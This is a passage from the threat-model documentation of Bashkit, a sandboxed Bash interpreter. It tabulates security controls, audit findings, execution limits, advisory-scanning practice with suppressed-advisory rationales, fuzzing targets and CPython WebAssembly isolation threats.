| Completion spec cap (1024 x 64 KiB), bind change cap (1024 x 4 KiB) | TM-DOS-132 | `interpreter/completion.rs`, `interpreter/readline_bind.rs` | Yes |
| Single expansion of redirect targets | TM-INJ-026 | `interpreter/redirection.rs` | Yes |
| Out-of-band `failglob` refusal | TM-INJ-027 | `interpreter/mod.rs` | Yes |
| Command history caps | TM-DOS-094 | `limits.rs`, `interpreter/mod.rs`, `builtins/environ.rs` | Yes |
| Virtual filesystem | TM-ESC-001, TM-ESC-003, TM-ESC-033, TM-ESC-035 | `fs/memory.rs`, `fs/overlay.rs`, `fs/realfs.rs` | Yes |
| Filesystem limits | TM-DOS-005 to TM-DOS-010, TM-DOS-014 | `fs/limits.rs` | Yes |
| Path depth limit (100) | TM-DOS-012 | `fs/limits.rs` | Yes |
| Filename length limit (255) | TM-DOS-013 | `fs/limits.rs` | Yes |
| Path length limit (4096) | TM-DOS-013 | `fs/limits.rs` | Yes |
| Path char validation | TM-DOS-015 | `fs/limits.rs` | Yes |
| Archive bomb protection | TM-DOS-007, TM-DOS-102, TM-NET-013 | `builtins/archive.rs` | Yes |
| Path normalization | TM-ESC-001, TM-ESC-033, TM-INJ-005 | `fs/mod.rs`, `fs/realfs.rs` | Yes |
| VFS-only symlink following, 40-link cap | TM-ESC-002, TM-DOS-011 | `fs/follow.rs` | Yes |
| Network allowlist | TM-INF-010, TM-NET-001 to TM-NET-007 | `network/allowlist.rs` | Yes |
| URL scheme, host and port matching | TM-NET-015, TM-NET-016, TM-NET-017 | `network/allowlist.rs` | Yes |
| Sandboxed eval/bash/sh, no exec | TM-ESC-005 to TM-ESC-008, TM-ESC-015, TM-INJ-003 | `interpreter/mod.rs` | Yes |
| Fail-point testing | All controls | `security_failpoint_tests.rs` | Yes |
| Builtin panic catching | TM-INT-001, TM-INT-002, TM-INT-006 | `interpreter/mod.rs` | Yes |
| Date format validation | TM-INT-003 | `builtins/date.rs` | Yes |
| Error message sanitization | TM-INT-004, TM-INT-005 | `error.rs` | Yes |
| HTTP response size limit | TM-NET-008, TM-NET-012 | `network/client.rs` | Yes |
| HTTP connect timeout | TM-NET-009 | `network/client.rs` | Yes |
| HTTP read timeout | TM-NET-010 | `network/client.rs` | Yes |
| No auto-redirect | TM-NET-011, TM-NET-014 | `network/client.rs` | Yes |
| No host proxy | TM-NET-033 | `network/client.rs` | Yes |
| Log value redaction | TM-LOG-001 to TM-LOG-004 | `logging_impl.rs` | Yes |
| Log injection prevention | TM-LOG-005, TM-LOG-006 | `logging_impl.rs` | Yes |
| Log value truncation | TM-LOG-007, TM-LOG-008 | `logging_impl.rs` | Yes |
| Python resource limits | TM-PY-001 to TM-PY-003 | `builtins/python.rs` | Yes |
| SQLite opt-in and limits | TM-SQL-001 to TM-SQL-014 | `builtins/sqlite/` | Yes |
| Path char validation (Unicode) | TM-DOS-015, TM-UNI-003, TM-UNI-011, TM-UNI-012, TM-UNI-013 | `fs/limits.rs` | Yes (bidi, zero-width, deprecated format, annotations, tags) |
| Builtin panic catching | TM-INT-001, TM-UNI-001, TM-UNI-002, TM-UNI-015, TM-UNI-016, TM-UNI-017 | `interpreter/mod.rs` | Yes (catch_unwind) |
| Reviewed competitor fixtures | TM-INF-032 | `tests/fixtures/competitor-regressions/`, `competitor_regression_tests.rs` | Yes |

### Controls (From 2026-03 Security Audit)

| Finding | Threat IDs | Required Control | Status |
|---------|------------|------------------|--------|
| Wrapping arithmetic | TM-DOS-029 | `wrapping_*` ops, clamp shift/exponent | **MITIGATED** |
| VFS limit enforcement on public API | TM-ESC-012 | `validate_path()` + `check_write_limits()` in `add_file()` / `restore()` | **MITIGATED** |
| Custom jaq env function | TM-INF-013, TM-ISO-004 | Read from `ctx.env`/`ctx.variables`, not `std::env` | **DONE** |
| Internal variable namespace isolation | TM-INJ-009 | `is_internal_variable()` rejection in every write path; `set` / `declare -p` filter | **MITIGATED** |
| Parser limit propagation | TM-DOS-030 | `Parser::with_limits()` in eval/source/trap/alias | **MITIGATED** |
| ExtGlob depth limit | TM-DOS-031 | Depth parameter in `glob_match_impl` (`interpreter/glob.rs:162,324`) | **MITIGATED** |
| Python wrapper input sanitization | TM-PY-023, TM-PY-024 | `shlex.quote()` on every interpolated path; per-call random heredoc delimiter via `secrets.token_hex(8)` | **MITIGATED** |
| Tar path validation | TM-INJ-010 | Resolved-path check + `starts_with(&extract_base)` in `archive.rs` | **MITIGATED** |
| Git branch name validation | TM-GIT-014 | `refs.rs::valid_name` in `contrib/git` rejects `..`, control chars, leading `/`, trailing `.lock` | **MITIGATED** |
| GIL release in execute_sync | TM-PY-025 | `Python::allow_threads()` around every `rt.block_on` in `bashkit-python/src/lib.rs` | **MITIGATED** |
| TOCTOU fix in append_file | TM-DOS-034 | Single write lock for read-check-write | **DONE** |
| OverlayFs combined limit accounting | TM-DOS-035, TM-DOS-036 | Use combined usage for limit checks, subtract overrides | **MITIGATED** |
| OverlayFs chmod CoW limits | TM-DOS-037 | Route copy-on-write through `check_write_limits()` | **MITIGATED** |
| OverlayFs recursive whiteout | TM-DOS-038 | Check ancestor whiteouts in `is_whiteout()` | **MITIGATED** |
| VFS-wide path validation | TM-DOS-039 | `validate_path()` in all path-accepting methods | **MITIGATED** |
| Custom builtin preservation | TM-ESC-014 | Clone builtins instead of `std::mem::take` | **DONE** |
| Python config preservation on reset | TM-PY-026 | `PyBash::reset` and `BashTool::reset` rebuild via `replace_live_bash_with_builder` | **MITIGATED** |
| JSON conversion depth limit | TM-PY-027 | `MAX_NESTING_DEPTH = 64` in `json_to_py_inner` / `py_to_json_inner` | **MITIGATED** |
| Cyclic nameref detection | TM-INJ-011 | Visited-set in `resolve_nameref()` breaks the cycle and returns the original name | **MITIGATED** |
| Error message sanitization gaps | TM-INF-016 | Consistent Display format, wrap external errors | **DONE** |
| 32-bit integer safety | TM-DOS-040 | `usize::try_from()` for `u64` casts in `network/client.rs` and `bashkit-python/src/lib.rs` | **MITIGATED** |

### Controls (From 2026-03 Deep Audit)

| Finding | Threat IDs | Required Control | Status |
|---------|------------|------------------|--------|
| Internal prefix injection via builtins | TM-INJ-012 to TM-INJ-015 | Add `is_internal_variable()` check to `declare`, `readonly`, `local`, `export` | **MITIGATED** |
| Missing `_ARRAY_READ_` in prefix guard | TM-INJ-016 | Add prefix to `is_internal_variable()` | **MITIGATED** |
| Internal marker info leak | TM-INF-017 | Filter internal vars from `set` and `declare -p` output | **MITIGATED** |
| Brace expansion DoS | TM-DOS-041, TM-DOS-042 | Cap range size and total expansion count | **MITIGATED** |
| Arithmetic overflow in side-effect operations | TM-DOS-043 | Use wrapping arithmetic for compound assignment and prefix/postfix increment/decrement | **MITIGATED** |
| Lexer stack overflow | TM-DOS-044 | Depth tracking in `read_command_subst_into` (lexer) + interpreter call-depth counter | **MITIGATED** |
| Cmd subst OOM via state cloning | TM-DOS-088 | `max_subst_depth` limit in `ExecutionLimits` | **DONE** |
| OverlayFs symlink limit bypass | TM-DOS-045 | `check_write_limits()` + `validate_path()` in `symlink()` | **MITIGATED** |
| MountableFs path validation gap | TM-DOS-046 | `validate_path()` in all MountableFs methods | **MITIGATED** |
| VFS copy/rename semantic bugs | TM-DOS-047, TM-DOS-048 | Fix limit check in copy(), type check in rename() | **MITIGATED** |
| Date time info leak | TM-INF-018 | Closed UTC timezone default + sandbox-only `TZ` (IANA zone or POSIX rule); `fixed_epoch` / `epoch_offset` for clock virtualization | **MITIGATED** |
| Python BashTool.reset() drops limits | TM-PY-028 | `BashTool::reset` rebuilds via `replace_live_bash_with_builder` matching `PyBash::reset` | **MITIGATED** |
| yq parser/evaluator/output limits | TM-DOS-101 | Pre-deserialization alias rejection, serde_norway depth 128, Bashkit depth 100, 4096 documents, aggregate budget, shared jaq controls, final rendered-output cap | **MITIGATED** |
| Template engine depth limit | TM-DOS-052 | `depth` parameter on `render_template_inner` with `MAX_TEMPLATE_DEPTH = 100` | **MITIGATED** |
| Unzip path traversal validation | TM-INJ-017 | `validate_extract_entry_path` rejects non-`Normal` components in `zip_cmd.rs` | **MITIGATED** |
| Dotenv internal variable guard | TM-INJ-018 | `is_internal_variable()` check in `Dotenv::execute` (`builtins/dotenv.rs:138`) | **MITIGATED** |
| Session-level cumulative counters | TM-ISO-005 | `SessionLimits` caps cumulative commands and `exec()` calls across the lifetime of a `Bash` instance | **MITIGATED** |
| Per-instance memory budget | TM-ISO-006 | `MemoryLimits` capping variable count, total bytes, array entries, function count, function body bytes | **MITIGATED** |
| jq file binding amplification | TM-DOS-062 | `MAX_FILE_VAR_REQUESTS` and `MAX_FILE_VAR_BYTES` bound `--rawfile` / `--slurpfile` globals | **MITIGATED** |
| jq control normalization amplification | TM-DOS-100 | Single-pass work charge plus live-intermediate lease grown before allocation | **MITIGATED** |
| Heredoc suffix re-injection CPU amplification | TM-DOS-064 | Charge re-injected heredoc rest-of-line suffix length to parser fuel | **MITIGATED** |

---

## Recommended Limits for Production

All execution counters reset per `exec()` call. Each script invocation gets a fresh
budget; hitting a limit in one call does not affect subsequent calls on the same instance.

```rust
ExecutionLimits::new()
    .max_commands(10_000)              // Per-exec() (TM-DOS-002, TM-DOS-004, TM-DOS-019)
    .max_loop_iterations(10_000)       // TM-DOS-016, TM-DOS-017
    .max_total_loop_iterations(1_000_000) // TM-DOS-018 (nested loop cap)
    .max_function_depth(16)            // TM-DOS-020, TM-DOS-021
    .timeout(Duration::from_secs(30))  // TM-DOS-023
    .parser_timeout(Duration::from_secs(5))  // TM-DOS-024
    .max_input_bytes(10_000_000)       // TM-DOS-001 (10MB)
    .max_ast_depth(100)                // TM-DOS-022 (also inherited by child parsers: TM-DOS-021)
    .max_parser_operations(100_000)    // TM-DOS-024 (also inherited by child parsers: TM-DOS-021)
    .max_history_entries(1_000)        // TM-DOS-094
    .max_history_bytes(1_048_576)      // TM-DOS-094
    .max_history_output_bytes(1_048_576) // TM-DOS-094
// Note: MAX_ARITHMETIC_DEPTH (50) is a compile-time constant in interpreter (TM-DOS-026)
// Note: AWK_MAX_PARSER_DEPTH (100) is a compile-time constant in builtins/limits.rs (TM-DOS-027)
// Note: MAX_JQ_JSON_DEPTH (100) is a compile-time constant in builtins/jq/ (TM-DOS-027)
// Note: MAX_FILE_VAR_REQUESTS (128) and MAX_FILE_VAR_BYTES (16MiB) cap jq file bindings (TM-DOS-062)

// Path validation limits (applied via FsLimits):
FsLimits::new()
    .max_path_depth(100)           // TM-DOS-012
    .max_filename_length(255)      // TM-DOS-013
    .max_path_length(4096)         // TM-DOS-013
// Note: validate_path() also rejects control chars and bidi overrides (TM-DOS-015)
```

---

## Caller Responsibilities

| Responsibility | Related Threats | Description |
|---------------|-----------------|-------------|
| Sanitize env vars | TM-INF-001, TM-INF-019, TM-INF-020 | Don't pass secrets to untrusted scripts (envsubst/template also expose env) |
| Use network allowlist | TM-INF-010, TM-NET-* | Default denies all network access |
| Sanitize output | TM-INJ-008 | Filter terminal escapes if displaying output |
| Set appropriate limits | TM-DOS-* | Tune limits for your use case |
| Sanitize displayed filenames | TM-UNI-003, TM-UNI-006, TM-UNI-011 | Strip zero-width/invisible/confusable chars before showing to users |
| Bidi sanitize script display | TM-UNI-014 | Strip bidi overrides if displaying script source to code reviewers |

---

## Testing Coverage

| Threat Category | Unit Tests | Fail-Point Tests | Threat Model Tests | Fuzz Tests | Proptest |
|----------------|------------|------------------|-------------------|------------|----------|
| Resource limits | ✅ | ✅ | ✅ | ✅ | ✅ |
| Filesystem escape | ✅ | ✅ | ✅ | - | ✅ |
| Injection attacks | ✅ | ❌ | ✅ | ✅ | ✅ |
| Information disclosure | ✅ | ✅ | ✅ | - | - |
| Network bypass | ✅ | ❌ | ✅ | - | - |
| HTTP attacks | ✅ | ❌ | ✅ | - | - |
| Multi-tenant isolation | ✅ | ❌ | ✅ | - | - |
| Parser edge cases | ✅ | ❌ | ✅ | ✅ | ✅ |
| Custom builtin errors | ✅ | ✅ | ✅ | - | - |
| Logging security | ✅ | ❌ | ✅ | - | ✅ |
| Unicode security | ✅ | ❌ | ✅ | ❌ | ❌ |

**Test Files**:
- `tests/integration/threat_model_tests.rs` - Threat-based security tests
- `tests/integration/unicode_security_tests.rs` - Unicode security tests (TM-UNI-*)
- `tests/security_failpoint_tests.rs` - Fail-point injection tests
- `tests/integration/builtin_error_security_tests.rs` - Custom builtin error handling tests
- `tests/integration/network_security_tests.rs` - HTTP security tests (allowlist, size limits, timeouts)
- `tests/logging_security_tests.rs` - Logging security tests (redaction, injection)
- `tests/integration/competitor_regression_tests.rs` - third-party fixture provenance and execution boundary (TM-INF-032)

**Recommendations**:
- Add cargo-fuzz for parser and input handling
- Add proptest for Unicode string generation against builtin parsers (TM-UNI-001, TM-UNI-002, TM-UNI-015, TM-UNI-016, TM-UNI-017)
- Add fuzz target for awk/sed/expr/printf/cut/tr with multi-byte Unicode input
- Add property tests for network allowlist with multi-byte URL paths (TM-UNI-019)

---

## Security Tooling

This section documents the security tools used to detect and prevent vulnerabilities in Bashkit.

### Static Analysis Tools

| Tool | Purpose | CI Integration | Frequency |
|------|---------|----------------|-----------|
| **cargo-audit** | CVE scanning for cargo dependencies | ✅ Required | Every PR + nightly |
| **pnpm audit** | CVE scanning for npm dependencies | ✅ Required | Every PR + nightly |
| **OSV** | CVE scanning for PyPI dependencies | ✅ Required | Every PR + nightly |
| **cargo-deny** | License + advisory checks | ✅ Required | Every PR |
| **cargo-clippy** | Lint with security-focused warnings | ✅ Required | Every PR |
| **cargo-geiger** | Count unsafe code blocks | ✅ Informational | Nightly |

**cargo-audit** scans every `Cargo.lock` in the tree against the RustSec Advisory
Database, **pnpm audit** every `pnpm-lock.yaml` against the GitHub Advisory
Database, and **OSV** every `uv.lock` against osv.dev; **cargo-geiger**
(`--all-features`) tracks unsafe code usage to keep it minimal and audited.

The advisory scan runs on a schedule as well as on push, because an advisory is
published against code that has not changed: a push-only scan leaves `main`
unaudited for as long as nobody pushes. `scripts/audit-lockfiles.sh` is the one
implementation, called by the CI `audit` job and the nightly `advisories` job.
It audits all three ecosystems on every run and reports each separately, so one
ecosystem's advisory never masks another's.

The repository holds **seven** independent cargo workspaces — each carries a
`[workspace]` table and so resolves its own lockfile: the root plus
`contrib/llm`, `crates/bashkit/fuzz`, `examples/hyperlight`,
`examples/hyperlight/host`,
`crates/bashkit-js/test-fixtures/random-fs` and
`crates/bashkit-python/test-fixtures/random-fs`. A root-only scan sees only the
first, so CI **discovers** every `Cargo.lock` in the tree and audits each one
rather than keeping a list.

All of those lockfiles are committed, so a fresh checkout, which is what CI
audits, has every one.

That is deliberate. The hand-maintained list failed twice: the fuzz lockfile
drifted onto an unsound `anyhow` before it was added, and
`examples/hyperlight/host` accumulated 16 advisories — including two critical
sandbox-escape issues in `wasmtime` 38.x — because nothing audited it either.
Discovery removes the step a new workspace can forget.

Dependabot still needs explicit directories (it cannot glob), so **that** list
does have to grow with each new workspace — and it had already drifted:
`crates/bashkit-python/test-fixtures/random-fs` had no entry while its napi
twin did, leaving its `pyo3` unwatched by the one mechanism that watched it.
All are covered now, and `scripts/tests/test_dependabot_coverage.py` fails
when any cargo, pnpm or uv workspace in the tree has none, because "remember to
add it" is the step that keeps going wrong. A missing entry is quiet by nature:
nothing fails, no PR opens, and the dependency just stops being watched.

#### Every ecosystem's lockfiles are advisory-scanned

The scan covers all three ecosystems the tree resolves dependencies in, by the
same discovery rule and from the same entry point:

| Ecosystem | Discovers | Audits with | Lockfiles |
|-----------|-----------|-------------|-----------|
| cargo | `Cargo.lock` | `cargo audit` | every one of the eight workspaces above |
| npm (pnpm) | `pnpm-lock.yaml` | `pnpm audit` via `scripts/lib/npm_audit.py` | `crates/bashkit-js`, `site`, `examples`, `examples/browser`, `examples/bashkit-pi` |
| PyPI (uv) | `uv.lock` | OSV via `scripts/lib/pypi_audit.py` | `examples/docs-grep-agent` |

Each ecosystem asserts its own floor: discovering no lockfile of a kind fails
the scan rather than quietly narrowing it, the same rule that already applied
to a missing `Cargo.lock`.

Neither non-cargo scan needs an install step. `pnpm audit` resolves the
dependency tree from `pnpm-lock.yaml`, and the PyPI scan reads `uv.lock` with
the standard library, so the `audit` job adds pnpm and node to PATH and nothing
else. That matters for `examples/docs-grep-agent`, which no workflow builds —
it is now audited without becoming a build target.

Both wrappers **fail closed**. Output that cannot be parsed, an unreachable
registry, an unreadable lockfile, or a batch response of the wrong size is
reported as a failed scan, never as a clean one: a scan is at its most
reassuring exactly when it has stopped working.

One case is worth naming because it is invisible by construction. `pnpm audit`
reports *its own* failures as a well-formed JSON document with an `error` key
(`ERR_PNPM_BROKEN_LOCKFILE`, `ERR_PNPM_OUTDATED_LOCKFILE`), not as unparseable
output or a missing document. Such a report parses cleanly and carries no
advisories, so a naive reader cannot distinguish "the lockfile is unreadable"
from "nothing found" — a lockfile the scan could not read would pass. The
wrapper therefore rejects any document with an `error` key, and requires
`metadata.vulnerabilities` as positive evidence that an audit actually ran,
rather than inferring success from the absence of advisories.

Why this was cargo-only until 2026-10-02, and why that was not visible:
Dependabot covers the npm and PyPI directories for version bumps, which is not
a scan. It opens a PR when a dependency has a newer release, so an advisory
against a pinned transitive dependency surfaces only if some bump happens to
move it; between bumps the ecosystem went unaudited and nothing failed. On
2026-10-01 seven advisories (four high) were found by hand sitting in three
lockfiles — `brace-expansion` 2.1.4 and `fast-uri` 3.1.7 under stale
`pnpm.overrides` security floors, `urllib3` 2.7.0 under `requests`. All were
transitive and dev- or example-only, so nothing shipped to a consumer and no
job was ever going to complain.

The same lesson as 2026-08-22 and 2026-09-27, one ecosystem out rather than one
workspace in: coverage that stops at an ecosystem boundary is quiet, not clean.
Closing it meant scanning npm and PyPI beside cargo rather than pinning floors
by hand — a hand-raised floor is a fix with an expiry date, since it drifts
again the moment the next advisory lands. The regression test for the whole
change is those same three lockfiles: restored to their pre-fix state, the scan
now reports all three `brace-expansion` advisories and all six `urllib3` OSV
ids and exits non-zero, where before it was green.

### Dynamic Analysis Tools

| Tool | Purpose | CI Integration | Frequency |
|------|---------|----------------|-----------|
| **cargo-fuzz** | LibFuzzer-based fuzzing | ✅ Scheduled | Nightly/Weekly |
| **Miri** | Undefined behavior detection | ✅ Required | Every PR |
| **proptest** | Property-based testing | ✅ Required | Every PR |

**cargo-fuzz** (`cargo +nightly fuzz run parser_fuzz`) finds crashes/hangs/memory issues in
parser and interpreter; **Miri** (`cargo +nightly miri test --lib`) detects UB in unsafe code;
**proptest** generates random inputs to test no-panic invariants and boundary conditions.

### Memory Safety Tools

| Tool | Purpose | When to Use |
|------|---------|-------------|
| **AddressSanitizer (ASAN)** | Memory errors, buffer overflow | Local testing, CI (optional) |
| **Miri** | UB detection in unsafe code | CI required |
| **cargo-careful** | Extra UB checks | Local development |

### Supply Chain Security

| Tool | Purpose | CI Integration |
|------|---------|----------------|
| **cargo-audit** | Known CVE detection (cargo) | ✅ Required |
| **pnpm audit** | Known CVE detection (npm) | ✅ Required |
| **OSV** | Known CVE detection (PyPI) | ✅ Required |
| **cargo-deny** | License compliance | ✅ Required |
| **Dependabot** | Automated dependency updates | GitHub-native; every workspace enumerated (6 cargo, 5 npm, 1 uv, plus github-actions), pinned by `scripts/tests/test_dependabot_coverage.py` |

#### Suppressed advisories

Every advisory suppression must be listed here with a rationale and a condition
for removal, a bare `--ignore` flag or `deny.toml` entry with no recorded
reasoning is not acceptable. `scripts/audit-lockfiles.sh` holds one list per
ecosystem — `IGNORED_ADVISORIES` (cargo, RustSec ids),
`IGNORED_NPM_ADVISORIES` and `IGNORED_PYPI_ADVISORIES` (GHSA, CVE or OSV ids) —
and `cargo deny` suppressions live in `deny.toml`; keep the cargo list and
`deny.toml` in sync so a local `cargo deny check advisories` matches CI.

A patched release is almost always reachable by a bump in the two non-cargo
ecosystems, because those dependencies are all dev- or example-only — so the
npm list carries only advisories published against the newest release of a
package, where there is nothing to upgrade to. `pnpm audit` has no suppression
flag of its own (it reads `pnpm.auditConfig.ignoreGhsas` from each project's
package.json), so filtering happens in the wrapper rather than across five
package.json files where it could drift. A suppressed finding is still printed,
so a stale suppression stays visible instead of becoming silently permanent.
Every id in any of the three lists must appear in the table below;
`scripts/tests/test_audit_lockfiles.py` fails when one does not, so a
suppression cannot be added without its rationale and removal condition. The `cargo audit` list may be the smaller of the
two — it carries only advisories that fail that scan — but never suppresses
something `cargo deny` still enforces, which `scripts/tests/test_audit_lockfiles.py`
checks.

| Advisory | Crate | Why suppressed | Remove when |
|----------|-------|----------------|-------------|
| RUSTSEC-2026-0543 | `chrono` | Unmaintained classification, not an exploit advisory; every published version is affected and no patched upgrade exists. Date and clock behavior still depends on it | `chrono` is removed from the dependency graph or resumes maintenance |
| RUSTSEC-2026-0733 | `eventsource-stream` | Panics when a stream starts with a byte order mark. Its newest release, 0.2.3, is affected (published 2026-12-29). Only `contrib/llm/Cargo.lock` has it, through the Everruns drivers; that crate is opt-in and not published. The stream comes from a provider that the host chose, not from the script. The panic happens while the command reads the reply, so the shell catches it (TM-INT-001): that `llm` command fails with status 1, and the script and later calls go on. Test: `a_reply_that_starts_with_a_byte_order_mark_fails_one_command` in `contrib/llm/tests/llm.rs` | A release above 0.2.3 fixes it, or the Everruns drivers leave the crate |
| GHSA-fc5q-39xc-vjpf | `picomatch` (npm) | ReDoS via a single repeated extglob branch (`+(*)`). The advisory covers `<= 4.0.7`, picomatch's whole release history, and lists no patched version. Build tooling only (`ava`, `@napi-rs/cli`, `vite`, `tinyglobby`, `astro`); every glob comes from repo config, not tenant input, and no published package resolves it | picomatch ships a release above 4.0.7 that patches it |
| PYSEC-2026-4403 | `orjson` (PyPI) | Hash collisions in `orjson.loads()` can substitute one JSON object key for another. Example-only: resolved by `examples/docs-grep-agent/uv.lock` through `langgraph-sdk` (required) and `langsmith`; no published bashkit package depends on it, so it is reachable only when someone runs that example locally (where the example's own prompt input does flow through langchain/langsmith serialization). The ignore applies to every `uv.lock`; a second lockfile that resolves orjson needs this entry revisited. Last affected version is 3.13.0, orjson's newest release, so no patched version exists (published 2026-12-10) | orjson ships a release above 3.13.0 that patches it |
| PYSEC-2026-4404 | `orjson` (PyPI) | Heap buffer overflow in `orjson.dumps()` when serializing strings followed by numbers. Example-only: resolved by `examples/docs-grep-agent/uv.lock` through `langgraph-sdk` (required) and `langsmith`; no published bashkit package depends on it, so it is reachable only when someone runs that example locally (where the example's own prompt input does flow through langchain/langsmith serialization). The ignore applies to every `uv.lock`; a second lockfile that resolves orjson needs this entry revisited. Last affected version is 3.13.0, orjson's newest release, so no patched version exists (published 2026-12-10) | orjson ships a release above 3.13.0 that patches it |
| PYSEC-2026-4405 | `orjson` (PyPI) | Use-after-free in `orjson.loads()` when decoding a released memoryview. Example-only: resolved by `examples/docs-grep-agent/uv.lock` through `langgraph-sdk` (required) and `langsmith`; no published bashkit package depends on it, so it is reachable only when someone runs that example locally (where the example's own prompt input does flow through langchain/langsmith serialization). The ignore applies to every `uv.lock`; a second lockfile that resolves orjson needs this entry revisited. Last affected version is 3.13.0, orjson's newest release, so no patched version exists (published 2026-12-10) | orjson ships a release above 3.13.0 that patches it |
| PYSEC-2026-4406 | `orjson` (PyPI) | Heap buffer overflow in `orjson.dumps()` when closing nested arrays. Example-only: resolved by `examples/docs-grep-agent/uv.lock` through `langgraph-sdk` (required) and `langsmith`; no published bashkit package depends on it, so it is reachable only when someone runs that example locally (where the example's own prompt input does flow through langchain/langsmith serialization). The ignore applies to every `uv.lock`; a second lockfile that resolves orjson needs this entry revisited. Last affected version is 3.13.0, orjson's newest release, so no patched version exists (published 2026-12-10) | orjson ships a release above 3.13.0 that patches it |

A suppression that stops matching is not evidence that it can be dropped (for
example, RustSec version ranges do not match pre-release versions). Before
removing any entry above, verify the advisory's own patched release, dependency
removal, or explicit upstream withdrawal rather than the scanner's silence.

Retired: RUSTSEC-2023-0071 (`rsa`, Marvin Attack timing sidechannel, TM-CRY-002).
RustSec updated the advisory with `patched = [">= 0.10.0"]` after `rsa` 0.10.0
shipped constant-time `crypto-bigint` modular arithmetic and PKCS#1 v1.5
implicit rejection, and `./Cargo.lock` resolves `rsa` 0.10.0 (no other lockfile
resolves `rsa`). With the recorded removal condition met, the suppression was
deleted from `deny.toml` and `scripts/audit-lockfiles.sh`.

Retired: RUSTSEC-2023-0089 (`atomic-polyfill`), whose removal condition was
upstream dropping the dependency. `postcard` gates `heapless` behind its
`heapless-cas` default feature, and `heapless` 0.7 is what pulled in
`atomic-polyfill`, so declaring `postcard` with `default-features = false`
drops both from the graph. The crate is now absent from every discovered
lockfile, which is dependency removal rather than scanner silence, so the
entry was deleted instead of kept.

Retired: [GHSA-vfj7-8cjw-p6xm](https://github.com/advisories/GHSA-vfj7-8cjw-p6xm)
(`braces`, npm), withdrawn by GitHub on 2026-10-23 at 12:53:02 UTC because it
was not a practically exploitable vulnerability. The AVA dev-only chain still
resolves braces 3.0.3; withdrawal is not evidence of patched parser code. That
exception was deleted rather than kept, so the npm list carries only the
picomatch entry above and any other finding fails normally.

The picomatch entry is the shape the paragraph above predicts: an advisory
published against a package's newest release, where the bump the other two
ecosystems rely on does not exist. GHSA-fc5q-39xc-vjpf was widened to include
4.0.7 on 2026-11-17, between a green push scan and the next nightly: 4.0.7 had
been the resolution in all three lockfiles since 2026-11-07 and audited clean
every push until that update, so the scan went red with nothing in the tree
changed. That is exactly the gap the scheduled caller exists to catch. Verify a patched release on npm before dropping the entry; picomatch
4.0.7 remaining `latest` is not a fix.

Cargo scans use `--deny unsound` across every discovered lockfile. Informational
soundness findings such as RUSTSEC-2026-0386 must fail the required audit gate,
not merely print a warning. Other documented risk decisions remain unchanged.

Retired: RUSTSEC-2026-0173 (`proc-macro-error2`, unmaintained). Its recorded
removal condition — "`tabled` releases a version without it" — was met by
`tabled` 0.22 / `tabled_derive` 0.12, which drops the dependency. The bench
harness was moved to 0.22 and the crate is gone from `Cargo.lock`, so the
suppression was deleted rather than left to rot. This is the shape a removal
should take: the dependency is actually gone, not merely unmatched.

### Fuzzing Targets

All 30 `cargo-fuzz` targets live under `crates/bashkit/fuzz/fuzz_targets/` and
assert no-panic, bounded execution, and diagnostic non-leak invariants
(`TM-INF-022`):

| Area | Targets (`crates/bashkit/fuzz/fuzz_targets/`) | Focus |
|------|-----------------------------------------------|-------|
| Shell front-end & analysis | `lexer_fuzz.rs`, `parser_fuzz.rs`, `arithmetic_fuzz.rs`, `conditional_regex_fuzz.rs`, `glob_fuzz.rs`, `analyze_fuzz.rs` | Parser hangs/recursion, tokenization, integer overflow, regex/glob DoS, static analysis |
| Text, patching & build builtins | `awk_fuzz.rs`, `sed_fuzz.rs`, `grep_fuzz.rs`, `printf_fuzz.rs`, `envsubst_fuzz.rs`, `template_fuzz.rs`, `patch_fuzz.rs`, `make_fuzz.rs` | UTF-8 boundary safety, regex/backtrack caps, format/template diagnostics, diff/patch path containment (`TM-ESC-036`), Makefile parsing |
| Structured data, archives & network | `jq_fuzz.rs`, `jq_lifecycle_fuzz.rs`, `yq_fuzz.rs`, `tomlq_fuzz.rs`, `csv_fuzz.rs`, `base64_fuzz.rs`, `archive_fuzz.rs`, `http_allowlist_fuzz.rs` | Parser/evaluator DoS, archive/decompression bombs, URL allowlist & SSRF private-IP blocking (`TM-NET-034`), diagnostic non-leak |
| Snapshots, terminal & embedded runtimes | `snapshot_fuzz.rs`, `terminal_fuzz.rs`, `sqlite_fuzz.rs`, `python_fuzz.rs`, `python_diff_fuzz.rs`, `cpython_fuzz.rs`, `cpython_http_fuzz.rs`, `ts_fuzz.rs` | Snapshot deserialization/integrity, terminal clamping (`TM-DOS-154`), SQLite pragma/budget bounds, Monty/CPython/ZapCode isolation, CPython HTTP bridge validation |

### Vulnerability Detection Matrix

| Vulnerability | cargo-audit | cargo-fuzz | Miri | proptest | ASAN |
|--------------|-------------|------------|------|----------|------|
| Known CVEs | ✅ | - | - | - | - |
| Parser crashes | - | ✅ | - | ✅ | ✅ |
| Stack overflow | - | ✅ | ✅ | - | ✅ |
| Buffer overflow | - | ✅ | ✅ | - | ✅ |
| Undefined behavior | - | - | ✅ | - | - |
| Integer overflow | - | ✅ | ✅ | ✅ | - |
| Infinite loops | - | ✅ | - | ✅ | - |
| Memory leaks | - | ✅ | - | - | ✅ |

---

## CPython WebAssembly Security (TM-PY-CPY)

The `cpython` feature runs real CPython 3.14 as a `wasm32-wasip1` guest on
Wasmtime's Pulley interpreter ([CPython WebAssembly Runtime](../runtimes/cpython-wasm.md)).
CPython itself is *not* trusted: a guest bug, a malicious script or a crafted
input may corrupt the guest's own linear memory. The boundary is the wasm
sandbox plus the WASI host in `builtins/cpython/wasi.rs`, which is the only
code that touches bashkit state.

```
python code -> CPython (wasm guest) -> wasi_snapshot_preview1 imports -> WASI host -> bashkit VFS / captured stdio
```

| ID | Threat | Severity | Mitigation | Test |
|----|--------|----------|------------|------|
| TM-PY-CPY-001 | Host filesystem access (absolute paths, `..`, `/proc`, symlinks) | Critical | Only the VFS is reachable; paths clamp at `/`; symlinks resolve inside the VFS only, `lstat` reports the link | `host_files_are_not_reachable`, `parent_traversal_is_clamped_at_vfs_root`, `host_system_paths_absent`, `rootfs_files_come_from_the_vfs_not_the_host`, `symlinks_resolve_inside_the_vfs_only` |
| TM-PY-CPY-002 | Tampering with or shadowing the stdlib | High | Stdlib zip is a read-only host overlay; tenant files next to it are not on `sys.path`; preloaded modules come from the snapshot | `stdlib_zip_is_read_only`, `vfs_files_cannot_shadow_stdlib` |
